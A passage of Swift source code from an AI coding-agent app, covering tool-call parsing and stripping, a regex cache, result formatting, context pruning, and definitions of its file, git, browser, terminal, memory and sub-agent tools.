              let endRegex = cachedRegexOpt(pattern: endPattern),
              let startMatch = startRegex.firstMatch(in: block, range: NSRange(block.startIndex..., in: block)),
              let startMatchRange = Range(startMatch.range, in: block) else {
            return nil
        }

        let contentStart = startMatchRange.upperBound
        let remaining = block[contentStart...]
        let remainingStr = String(remaining)
        guard let endMatch = endRegex.firstMatch(in: remainingStr, range: NSRange(remainingStr.startIndex..., in: remainingStr)),
              let endRange = Range(endMatch.range, in: remainingStr) else {
            return nil
        }

        let value = String(remainingStr[remainingStr.startIndex..<endRange.lowerBound])
        // Remove trailing quote if present
        if value.hasSuffix("\"") {
            return String(value.dropLast())
        }
        return value
    }

    /// Extract the last string field by name (for fields like "replace" at the end of JSON)
    private static func extractLastStringField(named name: String, from block: String) -> String? {
        let pattern = #""\#(name)"\s*:\s*""#
        guard let regex = cachedRegexOpt(pattern: pattern),
              let match = regex.matches(in: block, range: NSRange(block.startIndex..., in: block)).last,
              let matchRange = Range(match.range, in: block) else {
            return nil
        }

        // Take everything from after the opening " to the last "}
        let remaining = String(block[matchRange.upperBound...])

        // Find last "}  — strip the trailing "}
        if let lastBrace = remaining.lastIndex(of: "}") {
            var end = lastBrace
            // Walk back past whitespace and the closing "
            while end > remaining.startIndex {
                let prev = remaining.index(before: end)
                if remaining[prev].isWhitespace || remaining[prev].isNewline {
                    end = prev
                } else if remaining[prev] == "\"" {
                    end = prev
                    break
                } else {
                    break
                }
            }
            return String(remaining[remaining.startIndex..<end])
                .replacingOccurrences(of: "\\n", with: "\n")
                .replacingOccurrences(of: "\\\"", with: "\"")
        }

        return nil
    }

    // MARK: - Result Formatting

    /// Format a tool result for injection back into LLM context
    static func formatResult(_ result: ToolCallResult) -> String {
        if result.success {
            return """
            [Tool Result - \(result.tool)]
            \(result.output)
            [End Tool Result]
            """
        } else {
            return """
            [Tool Error - \(result.tool)]
            \(result.error ?? "Unknown error")
            [End Tool Error]
            """
        }
    }

    /// Format multiple results for context injection
    static func formatResults(_ results: [ToolCallResult]) -> String {
        results.map { formatResult($0) }.joined(separator: "\n\n")
    }

    /// Remove tool call blocks from text (for display purposes).
    /// Strips all supported XML and non-XML tool call formats, including tool-last bare JSON.
    /// Compiled regexes, cached by pattern.
    ///
    /// `stripToolCalls` builds eight-plus NSRegularExpressions, and COMPILING
    /// them — not matching — is the expensive part. It is called from
    /// `MessageView.displayContent`, i.e. from SwiftUI body evaluation, for
    /// every visible message, and during streaming the text changes on every
    /// token. Compiling per call showed up on device as repeated 0.4-0.5s main
    /// thread stalls with `extractBareToolJSON` under `MessageView.body`.
    /// Patterns are compile-time constants, so one compile each is enough.
    private static let regexCacheLock = NSLock()
    nonisolated(unsafe) private static var regexCache: [String: NSRegularExpression] = [:]


    /// Signature-compatible shim so every call site can use the cache.
    static func cachedRegexOpt(pattern: String, options: NSRegularExpression.Options = []) -> NSRegularExpression? {
        guard options.isEmpty else { return try? NSRegularExpression(pattern: pattern, options: options) }
        return cachedRegex(pattern)
    }

    static func cachedRegex(_ pattern: String) -> NSRegularExpression? {
        regexCacheLock.lock()
        if let hit = regexCache[pattern] { regexCacheLock.unlock(); return hit }
        regexCacheLock.unlock()

        // MUST be the real initializer — routing this through cachedRegexOpt
        // makes the two call each other forever (stack overflow, SIGSEGV).
        guard let compiled = try? NSRegularExpression(pattern: pattern) else { return nil }
        regexCacheLock.lock()
        regexCache[pattern] = compiled
        regexCacheLock.unlock()
        return compiled
    }

    /// Round 13: the stripping passes are quadratic in the number of tool blocks (176 KB of repeated closed fences took 2.4 s, 704 KB took 31 s, on the
    /// main thread in `MessageView`). Text over this size is shown as it is: it is display only, and a reply that large is not an answer a person reads
    /// as prose.
    static let maxStrippedLength = 40_000

    static func stripToolCalls(from text: String) -> String {
        guard text.utf16.count <= maxStrippedLength else { return text }
        var result = text

        let strip: (String) -> Void = { pattern in
            if let regex = cachedRegex(pattern) {
                result = regex.stringByReplacingMatches(
                    in: result,
                    range: NSRange(result.startIndex..., in: result),
                    withTemplate: ""
                )
            }
        }

        // The lazy `open ... close` patterns run only up to the last closing tag (see "Bounded XML scanning"), then the rest of
        // the text is appended unchanged: an unterminated tag costs one pass, not one pass per opening tag.
        let stripBounded: (String, String) -> Void = { pattern, close in
            guard let region = upToLastClose(result, close), let regex = cachedRegex(pattern) else { return }
            let head = String(result[region])
            let tail = String(result[region.upperBound...])
            let cleaned = regex.stringByReplacingMatches(in: head, range: NSRange(head.startIndex..., in: head), withTemplate: "")
            result = cleaned + tail
        }

        // 0a: <function_calls>...</function_calls> (Anthropic/Claude)
        stripBounded("<function_calls>[\\s\\S]*?</function_calls>", "</function_calls>")

        // 0a: Standalone <invoke>...</invoke> blocks (without wrapping function_calls)
        stripBounded("<invoke\\s+name=\"[^\"]+\">[\\s\\S]*?</invoke>", "</invoke>")

        // 0b: <tool_call>...</tool_call> (Hermes/Functionary JSON-in-XML)
        stripBounded("<tool_call>[\\s\\S]*?</tool_call>", "</tool_call>")

        // 0c: Simple element XML where the outer tag is a known tool name or alias
        let allToolNames = Set(knownTools).union(Set(toolNameAliases.keys))
        for name in allToolNames.sorted() where result.contains("<\(name)>") {
            stripBounded("<\(NSRegularExpression.escapedPattern(for: name))>[\\s\\S]*?</\(NSRegularExpression.escapedPattern(for: name))>", "</\(name)>")
        }

        // 1: ```tool...``` / ```json...``` fenced blocks that look like tools
        strip("```tool[\\s\\S]*?```")
        // Two lazy gaps: only on text of a size a reply can have (an unterminated fence costs a pass per fence).
        if result.utf16.count <= 30_000 { strip("```(?:json|JSON)?\\s*\\n\\{[\\s\\S]*?\"tool\"[\\s\\S]*?```") }

        // 2: `tool {...}` inline blocks
        strip("`tool\\s*\\{[^`]*\\}`")

        // 3: Bare tool JSON (tool-first OR tool-last) — remove by re-extracting and substituting
        let bare = extractBareToolJSON(from: result) + deepScanJSONObjects(in: result)
        for block in bare {
            if let range = result.range(of: block) {
                result.replaceSubrange(range, with: "")
            }
        }

        // Collapse leftover whitespace from removals
        if let re = cachedRegexOpt(pattern: #"[ \t]+\n"#) {
            result = re.stringByReplacingMatches(
                in: result,
                range: NSRange(result.startIndex..., in: result),
                withTemplate: "\n"
            )
        }
        if let re = cachedRegexOpt(pattern: #"\n{3,}"#) {
            result = re.stringByReplacingMatches(
                in: result,
                range: NSRange(result.startIndex..., in: result),
                withTemplate: "\n\n"
            )
        }

        return result.trimmingCharacters(in: .whitespacesAndNewlines)
    }

    // MARK: - Human-Readable Formatting

    /// Create a human-readable summary of a tool result for display in chat history.
    /// The full result is kept for LLM context; this is a shorter version for the UI.
    static func humanReadableResult(_ result: ToolCallResult) -> String {
        let icon: String
        let action: String

        switch result.tool {
        case "read_file":
            icon = "📄"
            action = "Read file"
        case "write_file":
            icon = "✏️"
            action = "Wrote file"
        case "edit_file":
            icon = "🔧"
            action = "Edited file"
        case "list_files":
            icon = "📁"
            action = "Listed files"
        case "run_command":
            icon = "⚡"
            action = "Ran command"
        case "web_search":
            icon = "🔍"
            action = "Web search"
        case "web_fetch":
            icon = "🌐"
            action = "Fetched URL"
        case "search_files":
            icon = "🔎"
            action = "Searched files"
        case "diff_files":
            icon = "📊"
            action = "Diffed files"
        case "undo_edit":
            icon = "↩️"
            action = "Undid edit"
        case "patch":
            icon = "🔀"
            action = "Applied patch"
        default:
            if result.tool.hasPrefix("mcp:") {
                icon = "🧩"
                action = "MCP: \(String(result.tool.dropFirst(4)))"
            } else {
                icon = "🔧"
                action = result.tool
            }
        }

        if result.success {
            let outputPreview = truncateOutput(result.output, maxLines: 6, maxChars: 400)
            return "\(icon) **\(action)** — success\n\(outputPreview)"
        } else {
            let errorMsg = result.error ?? "Unknown error"
            return "\(icon) **\(action)** — failed\n> \(errorMsg)"
        }
    }

    /// Create a combined human-readable summary for multiple tool results
    static func humanReadableResults(_ results: [ToolCallResult]) -> String {
        results.map { humanReadableResult($0) }.joined(separator: "\n\n---\n\n")
    }

    /// Truncate long output for display, keeping it readable
    private static func truncateOutput(_ text: String, maxLines: Int, maxChars: Int) -> String {
        let lines = text.components(separatedBy: "\n")
        var result: String
        if lines.count > maxLines {
            result = lines.prefix(maxLines).joined(separator: "\n")
            result += "\n… (\(lines.count - maxLines) more lines)"
        } else {
            result = text
        }
        if result.count > maxChars {
            result = String(result.prefix(maxChars)) + "…"
        }
        return "```\n\(result)\n```"
    }

    /// Check if a message content string looks like raw tool result output
    /// (the [Tool Result - ...] format used for LLM context injection)
    static func isToolResultMessage(_ content: String) -> Bool {
        content.hasPrefix("[Tool Result -") || content.hasPrefix("[Tool Error -")
    }

    /// Prune old tool output content from conversation history to prevent context window overflow.
    /// Walks from newest to oldest, keeping recent tool results at full length and truncating older
    /// ones once the total tool output budget is exceeded. Non-tool messages are never truncated.
    ///
    /// - Parameters:
    ///   - history: The full conversation history ([Chat] from LLM.swift)
    ///   - maxToolOutputChars: Total character budget for tool output content (default 80K ≈ 20K tokens)
    /// - Returns: A copy of history with older tool outputs truncated as needed
    static func pruneToolOutputs(from history: [Chat], maxToolOutputChars: Int = 80_000) -> [Chat] {
        var result = [Chat](history)
        var budgetRemaining = maxToolOutputChars

        // Walk newest → oldest, consuming budget from recent results first
        for i in stride(from: history.count - 1, through: 0, by: -1) {
            let chat = history[i]
            guard chat.role == .user && isToolResultMessage(chat.content) else { continue }

            let charCount = chat.content.count
            if charCount <= budgetRemaining {
                // Fits fully in budget — keep as-is
                budgetRemaining -= charCount
            } else if budgetRemaining > 600 {
                // Partial keep: show as much as budget allows, append truncation note
                let keepChars = budgetRemaining - 200
                let truncationNote = "\n[...output truncated to fit context window — use read_file to re-read if needed...]\n[End Tool Result]"
                let truncated = String(chat.content.prefix(keepChars)) + truncationNote
                result[i] = Chat(role: chat.role, content: truncated)
                budgetRemaining = 0
            } else {
                // Budget exhausted — replace with minimal header-only placeholder
                let firstLine = chat.content.components(separatedBy: "\n").first ?? "[Tool Result]"
                let placeholder = "\(firstLine)\n[...truncated — re-read file if needed...]\n[End Tool Result]"
                result[i] = Chat(role: chat.role, content: placeholder)
            }
        }

        return result
    }

    /// Convert raw tool result message content into a human-readable form for display.
    /// Handles the [Tool Result - tool_name]\n...\n[End Tool Result] format.
    static func humanReadableFromRawResult(_ content: String) -> String {
        var parts: [String] = []

        // Split by [End Tool Result] / [End Tool Error] boundaries to handle multiple results
        let resultPattern = "\\[Tool (?:Result|Error) - ([^\\]]+)\\]\\n([\\s\\S]*?)\\[End Tool (?:Result|Error)\\]"
        guard let regex = cachedRegexOpt(pattern: resultPattern) else {
            return content
        }

        let nsContent = content as NSString
        let matches = regex.matches(in: content, range: NSRange(location: 0, length: nsContent.length))

        for match in matches {
            guard match.numberOfRanges >= 3 else { continue }

            let toolName = nsContent.substring(with: match.range(at: 1)).trimmingCharacters(in: .whitespaces)
            let body = nsContent.substring(with: match.range(at: 2)).trimmingCharacters(in: .whitespacesAndNewlines)
            let isError = nsContent.substring(with: match.range).contains("Tool Error")

            let icon: String
            switch toolName {
            case "read_file": icon = "📄"
            case "write_file": icon = "✏️"
            case "edit_file": icon = "🔧"
            case "list_files": icon = "📁"
            case "run_command": icon = "⚡"
            case "web_search": icon = "🔍"
            case "web_fetch": icon = "🌐"
            case "undo_edit": icon = "↩️"
            case "patch": icon = "🔀"
            case "multiedit": icon = "📝"
            case "git_diff": icon = "🔀"
            case "glob": icon = "🔎"
            case "todoread": icon = "📋"
            case "todowrite": icon = "✅"
            default: icon = "🔧"
            }

            let status = isError ? "failed" : "success"
            let truncated = truncateOutput(body, maxLines: 6, maxChars: 400)
            parts.append("\(icon) **\(toolName)** — \(status)\n\(truncated)")
        }

        return parts.isEmpty ? content : parts.joined(separator: "\n\n---\n\n")
    }
}

// MARK: - Native OpenAI-compatible tool definitions (Grok / OpenAI code sessions)

/// Builds API `tools` arrays and converts provider-native tool_calls into Ari's
/// prompted JSON form so the existing agent loop can execute them unchanged.
enum CodeSessionNativeTools {

    /// How many recent history turns to send when a code session is active.
    /// The old hard-coded 20 was far too short for multi-step agent loops.
    static let codeSessionHistoryTurns = 100
    /// Default history turns for ordinary chat.
    static let defaultHistoryTurns = 20
    /// Cap on parallel tool calls accepted from a single model response.
    static let maxParallelToolCalls = 8

    /// History window for a request: expand when code-session tools are active.
    static func historyTurnLimit(systemPrompt: String = "", tools: [[String: Any]] = []) -> Int {
        if !tools.isEmpty || systemPrompt.contains(LLM.codeSessionToolsBeginMarker) {
            return codeSessionHistoryTurns
        }
        return defaultHistoryTurns
    }

    /// Providers that accept OpenAI-style `tools` + `tool_calls` on chat/completions.
    static func supportsNativeTools(provider: ModelProvider) -> Bool {
        switch provider {
        case .grok, .openai:
            return true
        case .openAICompatible:
            // Servers wearing the OpenAI API vary: LM Studio and vLLM handle
            // native tool calls, some smaller runtimes 400 on the `tools`
            // field. The client retries without it on a 4xx, and this toggle
            // lets a user switch it off outright for a server that accepts
            // `tools` but answers badly. Text-parsed tool calls still work.
            return CustomEndpointSettings.nativeToolsEnabled
        default:
            return false
        }
    }

    /// OpenAI/xAI chat-completions tool definitions for the full Ari code-session surface.
    /// Must be called from the main actor (reads MCPManager's published tool list).
    @MainActor
    static func openAICompatibleToolDefinitions(includeMCP: Bool = true) -> [[String: Any]] {
        var tools: [[String: Any]] = [
            tool("read_file", "Read a file relative to a workspace root. Prefer start_line/end_line for large files.",
                 props: [
                    "path": prop("string", "Path relative to workspace root", required: true),
                    "start_line": prop("integer", "First 1-based line to read"),
                    "end_line": prop("integer", "Last 1-based line to read (inclusive)")
                 ],
                 required: ["path"]),
            tool("write_file", "Create or overwrite a file. Prefer edit_file/multiedit for existing files.",
                 props: [
                    "path": prop("string", "Path relative to workspace root", required: true),
                    "content": prop("string", "Full file contents", required: true)
                 ],
                 required: ["path", "content"]),
            tool("edit_file", "Exact search-and-replace edit. Search must match exactly once. File must have been read first.",
                 props: [
                    "path": prop("string", "Path relative to workspace root", required: true),
                    "search": prop("string", "Exact text to find", required: true),
                    "replace": prop("string", "Replacement text", required: true)
                 ],
                 required: ["path", "search", "replace"]),
            tool("list_files", "List files in a directory under the workspace.",
                 props: [
                    "path": prop("string", "Directory relative to workspace root"),
                    "recursive": prop("string", "\"true\" for recursive listing")
                 ],
                 required: []),
            // run_command is macOS-only — appended below after the shared catalog.
            tool("web_search", "Search the web. Returns titles, URLs, and snippets.",
                 props: ["query": prop("string", "Search query", required: true)],
                 required: ["query"]),
            tool("web_fetch", "Fetch a web page and return text content.",
                 props: [
                    "url": prop("string", "HTTPS URL to fetch", required: true),
                    "format": prop("string", "Optional format hint (markdown)")
                 ],
                 required: ["url"]),
            tool("search_files", "Regex search across workspace files.",
                 props: [
                    "pattern": prop("string", "Regex pattern", required: true),
                    "path": prop("string", "Subdirectory to search"),
                    "file_pattern": prop("string", "Glob filter e.g. *.swift"),
                    "max_results": prop("string", "Max matches (default 50)")
                 ],
                 required: ["pattern"]),
            tool("diff_files", "Unified diff between two files or a file and content.",
                 props: [
                    "path1": prop("string", "First file path", required: true),
                    "path2": prop("string", "Second file path"),
                    "content": prop("string", "String content to diff against path1")
                 ],
                 required: ["path1"]),
            tool("git_diff", "Show git diff for the workspace.",
                 props: [
                    "ref": prop("string", "Ref or range"),
                    "staged": prop("string", "\"true\" for staged changes"),
                    "path": prop("string", "Limit to path")
                 ],
                 required: []),
            tool("git_status", "Short-format git status with branch info.", props: [:], required: []),
            tool("git_log", "One-line commit log.",
                 props: [
                    "limit": prop("string", "Max commits (default 20)"),
                    "ref": prop("string", "Branch/commit"),
                    "path": prop("string", "Limit to path")
                 ],
                 required: []),
            tool("git_show", "Show a commit with stat + patch.",
                 props: [
                    "ref": prop("string", "Commit ref", required: true),
                    "path": prop("string", "Limit to path")
                 ],
                 required: ["ref"]),
            tool("git_add", "Stage a file or directory. Requires approval.",
                 props: ["path": prop("string", "Path to stage", required: true)],
                 required: ["path"]),
            tool("git_commit", "Create a commit. Requires approval.",
                 props: [
                    "message": prop("string", "Commit message", required: true),
                    "add_all": prop("string", "\"true\" to stage tracked changes"),
                    "amend": prop("string", "\"true\" to amend previous commit")
                 ],
                 required: ["message"]),
            tool("git_checkout", "Switch or create a branch. Requires approval.",
                 props: [
                    "ref": prop("string", "Branch or commit", required: true),
                    "create_branch": prop("string", "\"true\" to create branch")
                 ],
                 required: ["ref"]),
            tool("git_stash", "Stash push/pop/list/apply/drop. Requires approval except list.",
                 props: [
                    "action": prop("string", "push|pop|list|apply|drop"),
                    "message": prop("string", "Message for push")
                 ],
                 required: []),
            tool("git_push", "Push to remote. Requires approval.",
                 props: [
                    "remote": prop("string", "Remote name"),
                    "branch": prop("string", "Branch"),
                    "set_upstream": prop("string", "\"true\" for -u"),
                    "force": prop("string", "\"true\" for force-push")
                 ],
                 required: []),
            tool("git_pull", "Pull from remote. Requires approval.",
                 props: [
                    "remote": prop("string", "Remote name"),
                    "branch": prop("string", "Branch"),
                    "rebase": prop("string", "\"true\" for --rebase")
                 ],
                 required: []),
            tool("browser_open", "Open a workspace path, loopback/CDN URL, or (when Open Web is enabled) a public HTTPS site in the in-app browser. Works with every model in a Code Session.",
                 props: ["url": prop("string", "Workspace path, loopback URL, trusted CDN, or public HTTPS when Open Web is on", required: true)],
                 required: ["url"]),
            tool("browser_screenshot", "Screenshot the in-app browser page (auto-attached for vision models).",
                 props: [:], required: []),
            tool("browser_get_page_text", "Extract visible text from the current browser page.",
                 props: [:], required: []),
            tool("browser_info", "Get current URL, title, readyState, scroll position, and back/forward availability.",
                 props: [:], required: []),
            tool("browser_scroll", "Scroll the page: direction up|down|top|bottom, or a CSS selector to scroll into view.",
                 props: [
                    "direction": prop("string", "up|down|top|bottom, a CSS selector, or a ref_N to scroll into view", required: true),
                    "amount": prop("string", "Pixel delta for up/down (default 600)")
                 ],
                 required: ["direction"]),
            tool("browser_wait", "Wait until a CSS selector exists, optional text appears, or the page finishes loading.",
                 props: [
                    "selector": prop("string", "CSS selector to wait for"),
                    "text": prop("string", "Visible text to wait for"),
                    "timeout": prop("string", "Seconds (default 8, max 30)")
                 ],
                 required: []),
            tool("browser_back", "Navigate back in the browser history.", props: [:], required: []),
            tool("browser_forward", "Navigate forward in the browser history.", props: [:], required: []),
            tool("browser_select", "Choose an option in a <select> by value or visible label (target by ref or selector). Requires approval.",
                 props: [
                    "ref": prop("string", "ref_N from browser_read_page / browser_find"),
                    "selector": prop("string", "CSS selector for the <select> (alternative to ref)"),
                    "value": prop("string", "option value"),
                    "label": prop("string", "visible option text")
                 ],
                 required: []),
            tool("browser_eval", "Run JavaScript on the current page. Requires approval.",
                 props: ["js": prop("string", "JavaScript expression or block", required: true)],
                 required: ["js"]),
            tool("browser_console_logs", "Return captured console messages.",
                 props: [
                    "level": prop("string", "log|warn|error|info"),
                    "clear": prop("string", "\"true\" to clear after read")
                 ],
                 required: []),
            tool("browser_resize", "Resize sandboxed browser viewport.",
                 props: [
                    "width": prop("string", "Width px"),
                    "height": prop("string", "Height px"),
                    "reset": prop("string", "\"true\" to reset")
                 ],
                 required: []),
            tool("browser_zoom", "Set page zoom via CSS zoom.",
                 props: ["scale": prop("string", "Zoom scale 0.25–5.0", required: true)],
                 required: ["scale"]),
            tool("browser_click", "Click an element by ref (from browser_read_page/browser_find) or CSS selector. Requires approval.",
                 props: [
                    "ref": prop("string", "ref_N from browser_read_page / browser_find"),
                    "selector": prop("string", "CSS selector (alternative to ref)")
                 ],
                 required: []),
            tool("browser_type", "Type into an input/textarea/contenteditable by ref or CSS selector (keystroke-style events). Requires approval.",
                 props: [
                    "ref": prop("string", "ref_N from browser_read_page / browser_find"),
                    "selector": prop("string", "CSS selector (alternative to ref)"),
                    "text": prop("string", "Text to type", required: true),
                    "submit": prop("string", "\"true\" to submit form after typing")
                 ],
                 required: ["text"]),
            tool("browser_read_page", "YAML-style accessibility tree of the page; interactive elements get stable [ref_N] ids usable with click/type/select/form_input/hover/scroll_to.",
                 props: [
                    "filter": prop("string", "all (default) | interactive"),
                    "max_chars": prop("string", "Output cap (default 50000)")
                 ],
                 required: []),
            tool("browser_find", "Case-insensitive search over the accessibility tree; returns up to 20 elements with refs.",
                 props: ["query": prop("string", "Substring to look for in role/name/text/href", required: true)],
                 required: ["query"]),
            tool("browser_hover", "Hover an element by ref or selector (pointer/mouse over+enter+move).",
                 props: [
                    "ref": prop("string", "ref_N from browser_read_page / browser_find"),
                    "selector": prop("string", "CSS selector (alternative to ref)")
                 ],
                 required: []),
            tool("browser_form_input", "Set a form control's value by ref or selector (input/textarea/select/checkbox/radio/contenteditable), firing input+change. Requires approval.",
                 props: [
                    "ref": prop("string", "ref_N from browser_read_page / browser_find"),
                    "selector": prop("string", "CSS selector (alternative to ref)"),
                    "value": prop("string", "Value to set; \"true\"/\"false\" for checkboxes; option value or label for selects", required: true)
                 ],
                 required: ["value"]),
            tool("browser_key", "Press keys/chords on the focused element: Enter, Tab, Escape, ArrowDown, cmd+a, shift+Tab, ... (space-separated sequence). Requires approval.",
                 props: [
                    "keys": prop("string", "Space-separated keys or chords", required: true),
                    "repeat": prop("string", "Repeat the sequence N times (1–100)")
                 ],
                 required: ["keys"]),
            tool("browser_scroll_to", "Scroll an element into view by ref or selector.",
                 props: [
                    "ref": prop("string", "ref_N from browser_read_page / browser_find"),
                    "selector": prop("string", "CSS selector (alternative to ref)")
                 ],
                 required: []),
            tool("browser_network_log", "List recent network requests (fetch/XHR + document loads): id, status, method, type, size, time, URL.",
                 props: [
                    "urlPattern": prop("string", "Substring filter on URL"),
                    "limit": prop("string", "Max entries (default 50, max 200)"),
                    "clear": prop("string", "\"true\" to clear after listing")
                 ],
                 required: []),
            tool("browser_network_body", "Return the captured response body for a browser_network_log entry id (text/JSON only, 64 KB cap).",
                 props: ["id": prop("string", "Entry id from browser_network_log", required: true)],
                 required: ["id"]),
            tool("browser_tabs", "List/create/select/close browser tabs; create and select make that tab the target of other browser_* tools.",
                 props: [
                    "action": prop("string", "list | create | select | close", required: true),
                    "tab": prop("string", "1-based index or tab id (select/close)"),
                    "url": prop("string", "URL to open in the new tab (create)")
                 ],
                 required: ["action"]),
            tool("browser_batch", "Run several browser_* actions sequentially in one call, stopping at the first failure. Auto-safe only if every step is.",
                 props: ["actions": prop("string", "JSON array of {\"tool\": \"browser_*\", ...params} objects (max 25)", required: true)],
                 required: ["actions"]),
            tool("browser_zoom_region", "Screenshot a rectangle of the viewport (CSS px), upscaled, to inspect small UI.",
                 props: [
                    "x": prop("string", "Left edge (CSS px)", required: true),
                    "y": prop("string", "Top edge (CSS px)", required: true),
                    "width": prop("string", "Width (CSS px)", required: true),
                    "height": prop("string", "Height (CSS px)", required: true),
                    "scale": prop("string", "Magnification 1–4 (default 2)")
                 ],
                 required: ["x", "y", "width", "height"]),
            tool("undo_edit", "Revert the last edit/write for a file (session stack).",
                 props: ["path": prop("string", "File to undo; omit for most recent")],
                 required: []),
            tool("patch", "Atomic multi-file search/replace. All-or-nothing. Files must be read first.",
                 props: [
                    "changes": prop("string", "JSON array of {path, search, replace}", required: true)
                 ],
                 required: ["changes"]),
            tool("multiedit", "Atomic multi-edit on a single file. File must be read first.",
                 props: [
                    "path": prop("string", "File path", required: true),
                    "edits": prop("string", "JSON array of {search, replace}", required: true)
                 ],
                 required: ["path", "edits"]),
            tool("glob", "Find files by glob pattern, newest first.",
                 props: [
                    "pattern": prop("string", "Glob pattern", required: true),
                    "path": prop("string", "Base directory")
                 ],
                 required: ["pattern"]),
            tool("todoread", "Read the agent todo list for this session.", props: [:], required: []),
            tool("todowrite", "Replace the agent todo list.",
                 props: [
                    "todos": prop("string", "JSON array of {text, done}", required: true)
                 ],
                 required: ["todos"]),
            tool("memory_list", "List durable cross-session memory (global + current workspace).",
                 props: [
                    "scope": prop("string", "global|workspace|all (default all)")
                 ],
                 required: []),
            tool("memory_search", "Search cross-session memory by keyword.",
                 props: [
                    "query": prop("string", "Search text", required: true)
                 ],
                 required: ["query"]),
            tool("memory_add", "Save a durable fact/preference that survives conversation switches. Do not store secrets.",
                 props: [
                    "content": prop("string", "What to remember", required: true),
                    "scope": prop("string", "global (default) or workspace"),
                    "tags": prop("string", "Optional comma-separated tags")
                 ],
                 required: ["content"]),
            tool("memory_delete", "Delete a memory entry by short id (first 8 hex chars from memory_list).",
                 props: [
                    "id": prop("string", "Memory id", required: true)
                 ],
                 required: ["id"]),
            tool("memory_update", "Update an existing memory entry.",
                 props: [
                    "id": prop("string", "Memory id", required: true),
                    "content": prop("string", "New content"),
                    "tags": prop("string", "Optional comma-separated tags")
                 ],
                 required: ["id"]),
            tool("document_read", "Extract text from PDF, DOCX, XLSX, PPTX, RTF, or plain text in the workspace.",
                 props: ["path": prop("string", "Workspace-relative path", required: true)],
                 required: ["path"]),
            tool("document_create", "Create a simple document (txt, md, csv, html, or minimal docx) in the workspace.",
                 props: [
                    "path": prop("string", "Output path", required: true),
                    "format": prop("string", "txt|md|csv|html|docx", required: true),
                    "content": prop("string", "Document text content", required: true)
                 ],
                 required: ["path", "format", "content"]),
            tool("image_info", "Image dimensions and format for a workspace image.",
                 props: ["path": prop("string", "Image path", required: true)],
                 required: ["path"]),
            tool("view_image", "LOOK at an image file: attaches the picture itself to the conversation so you can see it on your next turn. Use this for any image on disk (screenshots, photos, renders, diagrams) instead of opening it in the browser and screenshotting it. Returns the attachment confirmation, not the pixels as text.",
                 props: [
                    "path": prop("string", "Path to the image (workspace-relative, or absolute for a file the user pointed you at)", required: true),
                    "max_dimension": prop("integer", "Longest edge to downsample to before attaching (default 1536)")
                 ],
                 required: ["path"]),
            tool("image_resize", "Resize a workspace image (aspect preserved if only one dimension given).",
                 props: [
                    "path": prop("string", "Source image", required: true),
                    "output": prop("string", "Output path (default: overwrites with _resized suffix)"),
                    "width": prop("integer", "Target width"),
                    "height": prop("integer", "Target height")
                 ],
                 required: ["path"]),
            tool("image_convert", "Convert image format (png/jpeg/heic/gif/webp by extension).",
                 props: [
                    "path": prop("string", "Source", required: true),
                    "output": prop("string", "Output path with new extension", required: true)
                 ],
                 required: ["path", "output"]),
            tool("image_adjust", "Adjust brightness/contrast of a workspace image (values roughly -1...1).",
                 props: [
                    "path": prop("string", "Source", required: true),
                    "output": prop("string", "Output path"),
                    "brightness": prop("string", "Default 0"),
                    "contrast": prop("string", "Default 0")
                 ],
                 required: ["path"]),
            tool("app_open", "Open a workspace file or https URL with the default app or a named app (macOS). Sandbox-safe launch, not full GUI control.",
                 props: [
                    "path": prop("string", "Workspace path or omit if url set"),
                    "url": prop("string", "https URL"),
                    "app": prop("string", "App name (Preview) or bundle id (com.apple.Preview)")
                 ],
                 required: []),
            tool("reveal_in_finder", "Reveal a workspace file in Finder (macOS).",
                 props: ["path": prop("string", "Workspace path", required: true)],
                 required: ["path"]),
            tool("terminal_list", "List interactive terminal sessions (id, title, cwd, alive, size). macOS.",
                 props: [:], required: []),
            tool("terminal_open", "Open a new interactive terminal tab (the user's login shell in a real PTY). Returns its id. Use for long-running or interactive programs (dev servers, REPLs, TUIs, watch tasks) — run_command is for one-shot commands.",
                 props: ["cwd": prop("string", "Workspace-relative directory to start in (default: workspace root)")],
                 required: []),
            tool("terminal_read", "Read the current terminal screen (and recent scrollback) as plain text.",
                 props: [
                    "id": prop("string", "Terminal id from terminal_open/terminal_list (default: most recent)"),
                    "lines": prop("integer", "Max lines from the bottom (default 60)")
                 ],
                 required: []),
            tool("terminal_send", "Type text into a terminal, followed by Enter unless enter=false. Returns the screen after a short wait. Opens a terminal if none exists.",
                 props: [
                    "id": prop("string", "Terminal id (default: most recent)"),
                    "text": prop("string", "Text to type", required: true),
                    "enter": prop("string", "\"false\" to type without pressing Enter"),
                    "wait": prop("string", "Seconds to wait before reading the screen (default 1, max 30)")
                 ],
                 required: ["text"]),
            tool("terminal_key", "Press a special key in a terminal: enter, tab, escape, backspace, up, down, left, right, home, end, pageup, pagedown, f1-f12, ctrl-c, ctrl-d, ctrl-z, ctrl-l, …",
                 props: [
                    "id": prop("string", "Terminal id (default: most recent)"),
                    "key": prop("string", "Key name", required: true)
                 ],
                 required: ["key"]),
            tool("question", "Ask the user one or more questions and wait for answers.",
                 props: [
                    "questions": prop("string", "JSON array of {text, options?}", required: true)
                 ],
                 required: ["questions"]),
            tool("batch", "Run multiple read-only tools in parallel (read_file, list_files, search_files, glob, web_search, web_fetch).",
                 props: [
                    "calls": prop("string", "JSON array of tool call objects", required: true)
                 ],
                 required: ["calls"]),
            tool("skill", "List or load agent skills.",
                 props: [
                    "action": prop("string", "list or load", required: true),
                    "id": prop("string", "Skill id when action=load")
                 ],
                 required: ["action"]),
            tool("task", "Spawn a sub-agent. mode=research (default, read-only) or mode=implement (isolated git worktree on a private branch; no push).",
                 props: [
                    "description": prop("string", "Short UI label", required: true),
                    "prompt": prop("string", "Full sub-agent instructions", required: true),
                    "mode": prop("string", "research (default) or implement"),
                    "branch": prop("string", "Optional branch name for implement (default ari/agent/<id>)"),
                    "base_ref": prop("string", "Optional base ref for implement worktree (default HEAD)"),
                    "max_iterations": prop("string", "Cap iterations (research default 10, implement 25)")
                 ],
                 required: ["description", "prompt"]),
            tool("worktree_list", "List Ari agent git worktrees under .ari/worktrees/.",
                 props: [:], required: []),
            tool("worktree_diff", "Tree-to-tree patch of an implement subagent branch vs base (name or branch).",
                 props: [
                    "name": prop("string", "Worktree short id from task result"),
                    "branch": prop("string", "Branch name e.g. ari/agent/a1b2c3d4"),
                    "base_ref": prop("string", "Base ref (default HEAD)")
                 ],
                 required: []),
            tool("worktree_merge", "Merge an agent branch into the main workspace HEAD (fast-forward or merge commit). Requires approval. Do not run inside an implement worktree.",
                 props: [
                    "branch": prop("string", "Branch e.g. ari/agent/a1b2c3d4"),
                    "name": prop("string", "Worktree short id (resolved to branch)"),
